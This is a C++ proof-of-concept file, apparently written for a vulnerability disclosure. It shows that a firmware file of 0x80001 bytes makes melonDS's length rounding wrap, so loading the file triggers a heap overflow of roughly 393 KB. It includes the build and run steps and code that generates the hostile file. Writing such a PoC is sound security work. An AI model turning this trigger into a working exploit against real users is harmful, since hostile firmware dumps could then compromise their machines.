// PoC: RIND-2026-015 — Firmware file-length wrap -> ~384 KB controlled heap overflow
//
// src/SPI_Firmware.cpp:190-210 (FixFirmwareLength):
//
//     u32 Firmware::FixFirmwareLength(u32 originalLength)
//     {
//         if (originalLength != 0x20000 && originalLength != 0x40000
//                                      && originalLength != 0x80000)
//         {
//             originalLength |= (originalLength >> 1); ... // round up to 2^32-1
//             originalLength++;                            // wraps to 0 if >= 0x80001!
//             if (originalLength > 0x80000) originalLength = 0x80000;
//             else if (originalLength < 0x20000) originalLength = 0x20000;
//         }
//         return originalLength;
//     }
//
// For a firmware file of length >= 0x80001, the round-up chain produces
// 0xFFFFFFFF and the ++ wraps to 0, which is clamped to 0x20000. The
// constructor (src/SPI_Firmware.cpp:255-270) then allocates the fixed
// 0x20000 buffer but reads the ORIGINAL file length into it:
//
//     FirmwareBufferLength = FixFirmwareLength(length);     // 0x20000
//     FirmwareBuffer = new u8[FirmwareBufferLength];
//     ...
//     Platform::FileRead(FirmwareBuffer, length, 1, file);  // length = file size!
//
// A 0x80001-byte (524,289) "firmware dump" makes fread write 524,289 bytes
// into a 131,072-byte buffer: ~393 KB of fully file-controlled heap
// overflow. Firmware dumps are a real distribution channel (patched dumps
// for Wi-Fi play), so this is a hostile-file RCE-class bug.
//
// Run:    ASAN_OPTIONS=detect_leaks=0 ./poc_firmware <0x80001-byte file>
// Expect: AddressSanitizer heap-buffer-overflow WRITE in fread via
//         Firmware::Firmware(Platform::FileHandle*).
//
// Build (from the repository root):
//   clang++ -std=c++17 -pthread -fsanitize=address,undefined -I melonDS/src \
//     poc/poc_firmware.cpp poc/platform_shim.cpp \
//     build-asan/src/libcore.a build-asan/src/teakra/src/libteakra.a \
//     -o poc_firmware

#include "SPI_Firmware.h"

#include <cstdio>
#include <cstring>

using namespace melonDS;

int main(int argc, char** argv)
{
    const char* path = (argc > 1) ? argv[1] : "fw_dump.bin";

    // create the hostile firmware file: length 0x80001 (wraps FixFirmwareLength)
    FILE* f = fopen(path, "wb");
    if (!f) { perror("fopen"); return 1; }
    u8 chunk[0x1000];
    memset(chunk, 0x41, sizeof(chunk));
    for (size_t i = 0; i < 0x80001 / sizeof(chunk); i++)
        fwrite(chunk, 1, sizeof(chunk), f);
    fwrite(chunk, 1, 0x80001 % sizeof(chunk), f);
    fclose(f);

    printf("poc_firmware: loading %s (524,289 bytes) via Firmware(file)\n", path);
    Platform::FileHandle* fh = Platform::OpenFile(path, Platform::FileMode::Read);
    Firmware fw(fh);              // real ctor from libcore.a
    Platform::CloseFile(fh);
    remove(path);

    printf("no crash -- not vulnerable\n");
    return 0;
}
